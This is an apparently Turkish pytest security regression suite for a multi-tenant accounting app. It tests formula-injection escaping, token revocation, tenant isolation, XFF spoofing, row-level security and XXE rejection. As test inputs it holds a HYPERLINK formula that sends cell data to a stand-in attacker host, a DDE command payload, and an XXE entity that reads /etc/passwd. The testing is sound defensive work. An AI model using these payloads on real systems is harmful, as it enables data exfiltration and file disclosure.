from __future__ import annotations

import io
import uuid

import pytest
from httpx import AsyncClient
from openpyxl import load_workbook
from sqlalchemy import text

from app.core.db import get_sessionmaker
from app.core.ratelimit import client_ip
from app.modules.disa_aktar.service import _csv_hucre
from app.modules.gelen_fatura.errors import GelenFaturaHata
from app.modules.gelen_fatura.parser import parse_ubl
from tests.conftest import musavir_eposta_dogrula
from tests.test_musavir import musavir_giris

CARI = {"unvan": "Guvenlik Test AS", "vergi_no": None, "tip": "musteri", "telefon": "555", "email": "a@b.co"}
PAROLA = "supersecret1"


def _email(prefix: str) -> str:
    return f"{prefix}-{uuid.uuid4().hex[:10]}@example.com"


def _formul_hucreleri(xlsx: bytes) -> list[str]:
    wb = load_workbook(io.BytesIO(xlsx))
    bulunan: list[str] = []
    for ws in wb.worksheets:
        for satir in ws.iter_rows():
            for hucre in satir:
                if hucre.data_type == "f":
                    bulunan.append(str(hucre.value))
    return bulunan


async def _davet_kabul_ve_giris(client: AsyncClient, tenant: dict, rol: str) -> dict:
    email = _email(rol)
    davet = await client.post(
        "/api/kullanicilar/davet", json={"email": email, "rol": rol}, headers=tenant["headers"]
    )
    assert davet.status_code == 201, davet.text
    kabul = await client.post(
        "/api/auth/davet-kabul",
        json={"kod": davet.json()["kod"], "ad": "Davetli", "parola": PAROLA},
    )
    assert kabul.status_code == 201, kabul.text
    login = await client.post(
        "/api/auth/login",
        json={"tenant_slug": tenant["slug"], "email": email, "password": PAROLA},
    )
    assert login.status_code == 200, login.text
    return {"Authorization": f"Bearer {login.json()['access_token']}"}


async def _musavir_kaydet(client: AsyncClient) -> dict:
    email = _email("musavir")
    r = await client.post(
        "/api/musavir/auth/register",
        json={"email": email, "password": PAROLA, "ad": "Test Musavir"},
    )
    assert r.status_code == 201, r.text
    await musavir_eposta_dogrula(email)
    return await musavir_giris(client, email, PAROLA)


async def test_kontrol_denetim_xlsx_formul_enjeksiyonu_anonim_user_agent(
    client: AsyncClient, make_tenant
) -> None:
    t = await make_tenant("denetim")
    zararli = '=HYPERLINK("http://saldirgan.example/?x="&A1,"tikla")'
    await client.post(
        "/api/auth/login",
        json={"tenant_slug": t["slug"], "email": t["email"], "password": "yanlis-parola"},
        headers={"User-Agent": zararli},
    )
    r = await client.get("/api/denetim/xlsx", headers=t["headers"])
    assert r.status_code == 200, r.text
    formuller = _formul_hucreleri(r.content)
    assert formuller == [], f"xlsx icinde calisabilir formul hucreleri var: {formuller}"


async def test_kontrol_disa_aktar_csv_formul_enjeksiyonu(client: AsyncClient, make_tenant) -> None:
    for zararli in ['=HYPERLINK("http://saldirgan.example")', "+cmd|' /C calc'!A0", "-2+3", "@SUM(1+1)"]:
        cikti = _csv_hucre(zararli)
        assert not cikti.startswith(("=", "+", "-", "@")), f"CSV hucresi formul olarak yorumlanabilir: {cikti!r}"


async def test_kontrol_musavir_logout_all_sonrasi_access_token_gecersiz(client: AsyncClient) -> None:
    pair = await _musavir_kaydet(client)
    h = {"Authorization": f"Bearer {pair['access_token']}"}
    assert (await client.get("/api/musavir/firmalar", headers=h)).status_code == 200
    assert (await client.post("/api/musavir/auth/logout-all", headers=h)).status_code == 204
    r = await client.get("/api/musavir/firmalar", headers=h)
    assert r.status_code == 401, f"logout-all sonrasi eski musavir access token hala calisiyor: {r.status_code}"


async def test_kontrol_musavir_parola_degisimi_sonrasi_eski_access_token_gecersiz(
    client: AsyncClient,
) -> None:
    pair = await _musavir_kaydet(client)
    h = {"Authorization": f"Bearer {pair['access_token']}"}
    yeni = "yenisifre123"
    r = await client.post(
        "/api/musavir/auth/change-password",
        json={"old_password": PAROLA, "new_password": yeni},
        headers=h,
    )
    assert r.status_code == 200, r.text
    eski = await client.get("/api/musavir/firmalar", headers=h)
    assert eski.status_code == 401, f"parola degisimi sonrasi eski access token hala calisiyor: {eski.status_code}"


async def test_kontrol_iptal_edilmis_firmaya_bekleyen_davet_ile_kullanici_eklenemez(
    client: AsyncClient, make_tenant
) -> None:
    t = await make_tenant("iptal-davet")
    email = _email("bekleyen")
    davet = await client.post(
        "/api/kullanicilar/davet", json={"email": email, "rol": "satis"}, headers=t["headers"]
    )
    assert davet.status_code == 201, davet.text
    iptal = await client.post(
        "/api/hesap/iptal", json={"parola": t["password"], "gerekce": "guvenlik testi"}, headers=t["headers"]
    )
    assert iptal.status_code == 200, iptal.text
    kabul = await client.post(
        "/api/auth/davet-kabul",
        json={"kod": davet.json()["kod"], "ad": "Gec Kalan", "parola": PAROLA},
    )
    assert kabul.status_code == 403, (
        f"iptal edilmis firmaya davet kabulu ile yeni kullanici eklendi: {kabul.status_code}"
    )
    giris = await client.post(
        "/api/auth/login",
        json={"tenant_slug": t["slug"], "email": email, "password": PAROLA},
    )
    assert giris.status_code == 401, giris.text


async def test_kontrol_gecersiz_xff_sahte_ip_dogrudan_baglantida_kabul_edilmemeli(monkeypatch) -> None:
    from starlette.requests import Request

    class _Ayar:
        trusted_proxy_count = 1
        trusted_proxies: list[str] = []

    monkeypatch.setattr("app.core.ratelimit.get_settings", lambda: _Ayar())
    istek = Request(
        {
            "type": "http",
            "method": "POST",
            "path": "/api/auth/login",
            "headers": [(b"x-forwarded-for", b"1.2.3.4")],
            "client": ("8.8.8.8", 4321),
            "query_string": b"",
        }
    )
    assert client_ip(istek) == "8.8.8.8", "proxy olmayan dogrudan baglantida X-Forwarded-For'a guvenildi"


async def test_kontrol_xff_proxy_sayisi_sifirken_yok_sayilir(monkeypatch) -> None:
    from starlette.requests import Request

    class _Ayar:
        trusted_proxy_count = 0
        trusted_proxies: list[str] = []

    monkeypatch.setattr("app.core.ratelimit.get_settings", lambda: _Ayar())
    istek = Request(
        {
            "type": "http",
            "method": "POST",
            "path": "/",
            "headers": [(b"x-forwarded-for", b"1.2.3.4")],
            "client": ("8.8.8.8", 4321),
            "query_string": b"",
        }
    )
    assert client_ip(istek) == "8.8.8.8"


async def test_kontrol_xxe_utf16_doctype_reddedilir() -> None:
    belge = (
        '<?xml version="1.0" encoding="UTF-16"?>'
        '<!DOCTYPE Invoice [<!ENTITY x SYSTEM "file:///etc/passwd">]>'
        '<Invoice xmlns="urn:oasis:names:specification:ubl:schema:xsd:Invoice-2">&x;</Invoice>'
    ).encode("utf-16")
    with pytest.raises(GelenFaturaHata):
        parse_ubl(belge)


RLS_ISTISNALARI = {
    "isler": (
        "is_al/is_bitir SECURITY DEFINER fonksiyonlari tablo sahibi olarak calisir ve tum kiracilarin "
        "isleri uzerinde durum gecisi yapar; FORCE uygulanirsa sahip rolu de politikaya tabi olur ve "
        "kiraci baglami olmadan hicbir is alinamaz. Uygulama baglantisi app_rw (NOBYPASSRLS, sahip degil) "
        "oldugu icin RLS uygulama rolu icin etkindir; ENABLE korunur."
    ),
}


async def test_kontrol_rls_tum_tenant_tablolarinda_acik(client: AsyncClient, make_tenant) -> None:
    async with get_sessionmaker()() as session:
        satirlar = (
            await session.execute(
                text(
                    """
                    SELECT c.relname, c.relrowsecurity, c.relforcerowsecurity
                    FROM pg_class c
                    JOIN pg_namespace n ON n.oid = c.relnamespace
                    WHERE n.nspname = 'public' AND c.relkind = 'r'
                      AND EXISTS (
                        SELECT 1 FROM information_schema.columns col
                        WHERE col.table_schema = 'public'
                          AND col.table_name = c.relname
                          AND col.column_name = 'tenant_id')
                    """
                )
            )
        ).all()
    eksik = [s[0] for s in satirlar if not (s[1] and (s[2] or s[0] in RLS_ISTISNALARI))]
    assert satirlar and eksik == [], f"RLS/FORCE eksik tenant tablolari: {eksik}"


async def test_kontrol_tenant_id_kolonsuz_tablolar_bilinen_listede(client: AsyncClient) -> None:
    async with get_sessionmaker()() as session:
        satirlar = (
            await session.execute(
                text(
                    """
                    SELECT c.relname FROM pg_class c
                    JOIN pg_namespace n ON n.oid = c.relnamespace
                    WHERE n.nspname = 'public' AND c.relkind = 'r'
                      AND NOT EXISTS (
                        SELECT 1 FROM information_schema.columns col
                        WHERE col.table_schema = 'public'
                          AND col.table_name = c.relname
                          AND col.column_name = 'tenant_id')
                    """
                )
            )
        ).scalars().all()
    bilinen = {
        "alembic_version",
        "tenants",
        "musavirler",
        "email_tokenlari",
        "mfa_kurtarma_kodlari",
        "user_roles",
        "doviz_kurlari",
        "musavir_denetim_kayitlari",
    }
    yeni = set(satirlar) - bilinen
    assert yeni == set(), f"tenant_id'siz ve RLS'siz yeni tablo incelenmeli: {yeni}"


async def test_kontrol_musavir_denetim_global_tablo_rls_ile_korunur() -> None:
    async with get_sessionmaker()() as session:
        durum = (
            await session.execute(
                text(
                    "SELECT relrowsecurity FROM pg_class "
                    "WHERE relname = 'musavir_denetim_kayitlari'"
                )
            )
        ).scalar_one()
        politika = await session.scalar(
            text(
                "SELECT count(*) FROM pg_policies "
                "WHERE tablename = 'musavir_denetim_kayitlari' AND policyname = 'musavir_kendi'"
            )
        )
    assert durum is True
    assert politika == 1


async def test_kontrol_idor_baska_tenant_carisi_okunamaz_degistirilemez(client: AsyncClient, make_tenant) -> None:
    a = await make_tenant("idor-a")
    b = await make_tenant("idor-b")
    olusan = await client.post("/api/cari", json=CARI, headers=a["headers"])
    assert olusan.status_code == 201, olusan.text
    cari_id = olusan.json()["id"]
    assert (await client.get(f"/api/cari/{cari_id}", headers=b["headers"])).status_code == 404
    assert (
        await client.patch(f"/api/cari/{cari_id}", json={"unvan": "Ele Gecirildi"}, headers=b["headers"])
    ).status_code == 404
    assert (await client.delete(f"/api/cari/{cari_id}", headers=b["headers"])).status_code == 404
    kendi = await client.get(f"/api/cari/{cari_id}", headers=a["headers"])
    assert kendi.json()["unvan"] == CARI["unvan"]


async def test_kontrol_musavir_yalniz_okur_ve_erisim_iptali_aninda_etkili(client: AsyncClient, make_tenant) -> None:
    t = await make_tenant("musavir-erisim")
    email = _email("musavir-erisim")
    davet = await client.post("/api/musavir-davet", json={"email": email}, headers=t["headers"])
    assert davet.status_code == 201, davet.text
    kayit = await client.post(
        "/api/musavir/auth/register", json={"email": email, "password": PAROLA, "ad": "Musavir"}
    )
    assert kayit.status_code == 201, kayit.text
    await musavir_eposta_dogrula(email)
    giris = await musavir_giris(client, email, PAROLA)
    mh = {"Authorization": f"Bearer {giris['access_token']}"}
    kabul = await client.post("/api/musavir/davetler/kabul", json={"kod": davet.json()["kod"]}, headers=mh)
    assert kabul.status_code == 204, kabul.text
    firmalar = (await client.get("/api/musavir/firmalar", headers=mh)).json()
    tid = next(f["tenant_id"] for f in firmalar if f["slug"] == t["slug"])
    tt = await client.post(f"/api/musavir/firmalar/{tid}/token", headers=mh)
    assert tt.status_code == 200, tt.text
    tenant_h = {"Authorization": f"Bearer {tt.json()['access_token']}"}
    assert (await client.post("/api/cari", json=CARI, headers=tenant_h)).status_code == 403
    assert (await client.get("/api/cari", headers=tenant_h)).status_code == 200
    assert (await client.get("/api/kullanicilar", headers=tenant_h)).status_code == 403
    iptal = await client.delete(f"/api/musavir-davet/{davet.json()['id']}", headers=t["headers"])
    assert iptal.status_code == 204, iptal.text
    assert (await client.get("/api/cari", headers=tenant_h)).status_code == 403
